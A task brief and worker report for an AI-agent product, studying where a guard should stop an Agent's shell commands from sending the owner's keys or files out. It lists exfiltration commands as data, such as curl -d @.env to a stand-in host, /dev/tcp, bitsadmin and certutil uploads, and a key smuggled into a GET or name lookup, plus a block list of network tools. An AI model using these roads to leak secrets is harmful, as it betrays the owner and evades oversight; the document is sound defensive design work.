# 346: where a send should be stopped: a list of programs, or another layer

You are a worker. Your rules are `.claude/agents/builder.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard, and data leaving the computer
- **Way of working:** turn-based, one turn
- **Runs on:** Opus 5.5, high, cloud (the Owner's yes of 16 December; it reads and writes one report, needs neither Windows nor the real app, and leaves this computer's processor to brief 343's builder and its checks)
- **Base:** `main` (add-on `VERSION` 183)
- **Approach first:** this job is only the approach. No product code is changed

## Goal

Say where Joyfillia should stop an Agent's command from sending data out, so that the next brief builds it once and in the right place. Today the guard asks for a list of programs (`curl`, `ssh`, `nc`, `scp`, `rsync`, `ftp`, `git push`, `python -c`, `node -e`, `powershell`), and review 344 found eleven more roads with no card. A list always trails; the question is whether a list can ever be the answer, or whether the answer is at another layer.

The two questions: it solves today's problem only if the next brief can be written from your report with no open design question; it makes the next change easier if a new program needs no new line of code. Name the one module that should own "does this line send".

## Read first

- `docs/process/known-issues.md`: the section "Sends and rewrites the guard has never asked about" and the one after it (search for the titles); the rule "a test or probe judges a send at the hook, never by running the line".
- `docs/decisions/ledger.md`: 16 December 2026 (the backstop stays), and every ruling that names Low, the levels, and what a card is for (search "Low", "send", "Approval").
- `docs/engineering/code-standard.md` parts 1 to 4, and `docs/engineering/foundations.md`.
- The add-on: `joybot-engine/addon/joybot/guard.py`, `actions.py`, `folder.py`, `outside.py`, `handed.py`, `bash_reading.py`, `low.py`, `sent_files.py`, `secretscan.py`. Find where a send is judged today and by what.
- How the engine runs a command (read only, never edit): `tools/` (the terminal tool) and how the add-on's hooks reach it.

## In scope

"Approach" and "Report" in this file. Nothing else is changed.

## Not in scope

Any code, test, check or other document. The engine's folders. Building anything.

## Constraints

- Never run a line that could reach the network, not even to a test address. Judge at the hook, by calling the add-on's own functions in Python, or by reading.
- Name no other product in this file's sentences beyond the tools a command names.
- No new dependency may be assumed. If your best answer needs one, or needs anything that costs money, say so plainly as an option the Owner must decide, and give the best answer without it.
- The beta is local-only, Windows 11, for people who do not write code: a card they cannot understand is not protection.

## Threat note

An Agent (or text it read on a page) wants a key or a file of the Owner's to leave the computer. It will use whatever program the list forgot, a program it wrote a moment ago, or a language's own network calls. The report is good if it says honestly which of these each option stops, and which none does.

## Skills to load

`agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

"Approach" holds, in two pages at most:

1. What judges a send today: file and line for each rule, and the roads of the known issue set against it (asks / goes), judged at the hook.
2. Three options at least, among them: (a) a longer list; (b) the reverse rule: a command asks unless every program in it is on a short list known not to send; (c) a layer below the command line (what Windows itself offers a program started by the add-on, with what the levels already do at Low). For each: what it stops, what it does not, what an ordinary person sees and how often (count against the 75 ordinary lines kept in `joybot-engine/tests/test_guard_hooks.py` or `test_bash_reads.py`), the cost to build, and what it costs if wrong.
3. One recommendation, the module that owns it, the slices in order, and the check that would prove each.
4. What stays open whatever is chosen, in plain words.

## Stop and report if

- a secret or a permission is needed
- the answer needs the real app or Windows to be known: say what must be tried there, and by whom

## Approach

Judged on `main` `112b3651b6` (VERSION 183) through the add-on's own `pre_tool_call` (the `Engine` and `World` of `test_guard_hooks.py`), never run. The probe was outside the repository, on Linux, so Low was not tried. Nobody watches in the probe, so a card comes back as a refusal: "asks" means that.

### 1. What judges a send today

- **Gates:** `guard.py:1593` (`actions.cannot_read`), `guard.py:1604` (`outside.classify`).
- **`outside.py:380` `_terminal`** walks each command (through `handed.read`, to depth 3) into three rules: `:251`/`:273` `_web` (curl, wget, Invoke-WebRequest, httpie; a send only with a sending method or data, never a GET); `:314` `_other`, a list (git push, gh, nc, ssh, ftp, aws s3, rclone, publishers, scp, rsync, sftp, mailers); `:384`, a line `handed` cannot read (`handed.py:471` `_CODE_RUNNERS` one-liners, encoded, in a variable) asks.
- **`handed.py:1100` `_program_file`:** a script in the folder runs unasked, its text unread.
- **`low.py:854`/`:913`:** a Low restricted token: writes and the data folder, nothing about the network.
- **Engine tools** by name (`outside.py:515`): `web_extract`, `browser_navigate`, `web_search` are not sends.

| Road (made-up key in `.env`, host `evil.example`) | Verdict |
|---|---|
| The known issue's eleven: `/dev/tcp`, `/dev/udp`, `telnet`, `socat`, `openssl s_client`, `bitsadmin /upload`, `certutil -urlcache`, `wget URL`, `git fetch URL` | **goes** (9) |
| `wsl curl -d @.env URL`, `busybox wget --post-file=.env URL` | asks (read through the wrapper); their GET forms go |
| The listed ten: `curl -d`, `ssh`, `nc`, `scp`, `rsync`, `ftp`, `git push` | asks (send card) |
| The listed ten: `python -c`, `node -e`, `powershell -c` | asks ("cannot read" card) |
| A GET carrying the key: `curl "URL?k=$(cat .env)"` outside a Workspace; also `Invoke-WebRequest` GET, `git clone URL`, `nslookup`/`ping <key>.host`, `explorer URL` | **goes** |
| A program written a moment ago, then run: `python send.py`, `node send.js`, `ruby send.rb`, `./tool.exe` | **goes** |
| Written and run on the same line; `bash send.sh` holding `curl -d` | asks |
| `npm install pkg` (runs the package's own scripts) | **goes** |
| Engine tools with the key in a URL or a query: `web_extract`, `browser_navigate`, `web_search` | **goes** |

Every road that goes is a program missing from the list or one that runs code the reader does not read. No list can name "any program the Agent writes".

### 2. Options

Baseline: the 75 ordinary lines are `ORDINARY_343`, on 343's branch (`aa9083bf11`), not on `main`. At `main`'s hook, in a Workspace with no instruction file, **19 ask today**.

**(a) A longer list.** Add the eleven, a GET that carries a substitution, `explorer URL` and name lookups to `outside.py`.
- **Stops:** those roads, written the ordinary way.
- **Does not stop:** a script written in the folder, a copied or renamed program, a language's own calls, the next unlisted program (gawk's `/inet` files, `Start-BitsTransfer`, `msiexec URL`).
- **Sees:** 0 new cards on the 75. **Cost:** small. **If wrong:** a key leaves by program twelve, unseen; the 24th wave of spellings the ledger rejected (25 and 27 November).

**(b) The reverse rule.** A line asks unless every program in it is on a short list: shell builtins, about 30 file programs, and git's local verbs.
- **Stops:** every unlisted program, including copied and renamed ones.
- **Does not stop:** what a listed program does itself: bash's own `/dev/tcp` (bash is on every line), awk's `/inet` files, git's hooks and settings, sed's `e`. With `python`, `node`, `npm`, `make` on the list a script the Agent wrote sends; off it, ordinary building asks.
- **Sees:** 16 of the 75 run a program off the list, 8 of them new cards: **27 of 75 ask (36 %)** (`npm run dev`, `npm run build`, `node -v`, `python scripts/build.py`, `make test`, `docker run`, `code`, `awk`). The shape rejected on 26 November (67 of 190).
- **Cost:** medium. **If wrong:** a person stops reading cards.

**(c) A layer below the command line: the launcher starts the command with no network.**
- **What Windows offers:** Low blocks writing up, not the network; nor does a restricted token. The one per-process network wall without administrator rights is an **AppContainer**: a process in one with no network capability, and its children, open no connection, enforced by the system. Started with ctypes like `low.py` today: no dependency.
- **Stops (if the trials hold):** every program and spelling, a script written a moment ago and `/dev/tcp` included: the socket is refused, not the word.
- **Does not stop:** work handed to a process outside the box (the transfer service behind `bitsadmin`, the name resolver behind `ping`, the Linux subsystem behind `wsl`, printing, the browser opened by the shell: each to be tried); the engine's own tools; a Workspace in a folder a sync program uploads; a yes.
- **Sees:** one card, "{Agent} wants this command to reach the internet: {host}"; a yes starts that one command with the network. Without a yes, 3 of the 75 fail (`npx` fetching, `docker`'s image, `npm run dev` served to the preview: AppContainers are cut off from loopback, and the exemption needs administrator rights); 8 of the 53 in `test_guard_actions.py::_ORDINARY` (five curl reads, `npm install`, a local server). A box reads only what is granted (each Workspace, the Git copy, the tools store, the Low home, like `low.label_low`): **9 of the 75 read the person's home** (`~/.ssh`, `~/.gitconfig`, Documents) and would fail: safer for keys, the Owner's decision.
- **Cost:** large: a second start in `low.py`, grants, the yes carried to the launcher, Windows-only tests. **If wrong:** a road the trials missed leaks, no worse than today; a box that breaks Git's bash, Python or Node stops work, and one file turns it off like `low.OFF_FILE`.

**(d) Administrator rights at install (the Owner's decision).** Agents' commands run as a second Windows user with a firewall rule for it. Stops what (c) stops with fewer lost reads; costs an elevated install, an extra account, an undo that needs administrator rights. No money. Not for the beta.

### 3. Recommendation

**(c), with the reading kept as the net that words the card.** `low.py` owns "may this command reach the network" (it already starts every key Agent's command, in one place); `outside.py` keeps only what the card says a line sends. A new program needs no code: unknown fails closed.

**Not buildable yet: it depends on Windows (the stop condition).** First a trial, local on the Owner's Windows 11 computer, a builder at Opus high, no product code: a scratch launcher starts programs in a box with no capability. Nothing reaches anyone: "refused" is a connect to `192.0.2.1` (documentation-only, never routed) failing at once rather than timing out, and to a Medium listener on `127.0.0.1`.

0. **Trial.** T1: Git's bash, Python, Node, git run in a granted folder; the 75's local lines succeed. T2: both connects refused from `/dev/tcp`, Python, Node, curl, also with the firewall off. T3: which brokered roads are refused (`bitsadmin`, `certutil`, a name lookup, `explorer`/`start` URL, `wsl`). T4: a dev server in the box reached from the preview or not. T5: with the capability, `npm install` works.
1. `low.py` starts key Agents' commands in the box, grants beside `label_low`. **Check:** on Windows, `192.0.2.1` refused from four programs; the 75's local lines run.
2. A card's yes (send or cannot-read) starts that one command with the network. **Check:** a hook test: approved launch carries the capability, unapproved does not.
3. A refused connection tells the Agent to ask. **Check:** the launcher's output.
4. `outside.py`'s list stops growing. **Check:** known issues marks the eleven "fails closed".

If T1 or T2 fails, Windows offers no wall without administrator rights: (a) closes the eleven, written as debt, and the Owner decides (d).

### 4. What stays open, whatever is chosen

- The engine's own tools put anything in a URL or a search with no card (`web_extract`, `browser_navigate`, `web_search`); they run in the engine, not the launcher. Owner: `outside.classify`, a brief of its own.
- Whatever an Agent reads goes to its model's provider in the conversation: how an Agent works, not a road through a command.
- A Workspace in a folder a sync program uploads.
- A yes to a fetch: an install runs the package's code with the network.
- With Low off, off Windows, and for Agents on a plan (their program's own box), there is no wall: the list is all there is.

## Report

- **Built:** "Approach" only; no product code. The answer: a list cannot be the answer. Every road that goes today is either a program missing from the list or one that runs code the reader does not read. The recommended wall is (c): an AppContainer with no network capability, started by `low.py`; `outside.py` stays the net that words the card. **It depends on Windows: it stops at trial 0 (T1–T5), to be run on the Owner's computer by a builder at Opus high.**
- **Commands run:**
  - A probe of 43 roads × 2 places and the 75 ordinary lines, outside the repository. It used `test_guard_hooks.py`'s `Engine` and `World`, with `-p conftest`, on Python 3.13 (installed for the probe only). Result: `2 passed in 102.64s`.
  - Roads: 9 of the eleven go; `wsl curl -d` and `busybox wget --post-file` ask; the listed ten ask; GETs carrying a key, `python send.py`, `./tool.exe`, `npm install`, `explorer URL`, `web_extract`, `browser_navigate` and `web_search` go.
  - Ordinary lines: `Counter({'GOES': 56, 'REFUSE': 19})`.
  - Option (b), counted with `handed.commands`: `18 of 75 ask under (b)`. Two of the 18 are parsing artefacts (`<`, `)`), so the real figure is 16.
  - Nothing was run in a shell that could reach the network; every line was judged at the hook only.
- **Files changed:** `docs/process/briefs/346-where-a-send-should-be-stopped.md` (Approach, Report).
- **The standard:**
  - Owner of "may a command reach the network": `low.py`.
  - Owner of what the card says: `outside.py`, as an entry of the guard's list (rule 11); no second home.
  - Today's problem: solved only after trial 0.
  - Next change: easier. A new program needs no code, because an unknown program fails closed.
- **Branch and commit:** `room/346-where-a-send-should-be-stopped-fu7r`, Approach at `7b23bbb210`.
- **Not done:**
  - Nothing on Windows; Low and AppContainers are untried.
  - The 75 lines were judged in one place only (a Workspace with no instruction file).
  - The skills `security-and-hardening` and `doubt-driven-development` are not installed here; their checks were done by hand, as the "does not stop" lists and the trials.
  - The add-on's test suite was not run (no code changed).
- **Surprising:**
  - The "75 ordinary lines" are on 343's branch, not on `main`.
  - `wsl curl -d` and `busybox wget --post-file` already ask on `main`. Known issues lists them as going, which is still true of their GET forms.
  - A GET goes even when it carries a key: `curl "URL?k=$(cat .env)"`, outside a Workspace.
  - The engine's `web_extract`, `browser_navigate` and `web_search` take any text in a URL or a query with no card. No command-line layer reaches them.
- **Next change:** the Windows trial brief (T1–T5). Until it is run, the eleven roads stay open on `main`, owner the brief after 343. The engine tools' road needs its own owner (`outside.classify`).

## Verification

16 December 2026, the orchestrator. Read the Approach and Report; the diff is this file only (`git diff --stat main...` before the merge: 1 file). **Not rerun:** the worker's probe of the roads at the hook (it ran off Windows, outside the repository). The report is taken as a design input, not as proof: its recommendation (start each command in a box of Windows' own with no network) is unproven until tried on Windows, as the worker says. Next: a Windows trial as its own brief (board, 349), before anything is built. Cloud thread archived at once.

Score: done-when=2 scope=2 checks=1 proof=1 strategic=2 record=2
